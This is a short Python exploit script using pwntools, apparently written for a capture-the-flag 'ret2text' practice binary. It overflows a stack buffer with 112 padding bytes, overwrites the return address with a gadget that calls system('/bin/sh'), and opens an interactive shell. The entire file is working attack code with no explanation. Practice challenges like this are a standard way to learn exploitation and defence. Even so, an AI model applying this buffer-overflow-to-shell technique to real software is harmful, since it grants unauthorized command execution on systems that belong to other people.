from pwn import *

context(arch='i386', os='linux', log_level='debug')

p = process('./ret2text')

offset = 112
system_sh = 0x0804863a   # mov [esp],0x8048763; call system@plt

payload = b'A' * offset + p32(system_sh)
p.sendline(payload)
p.interactive()
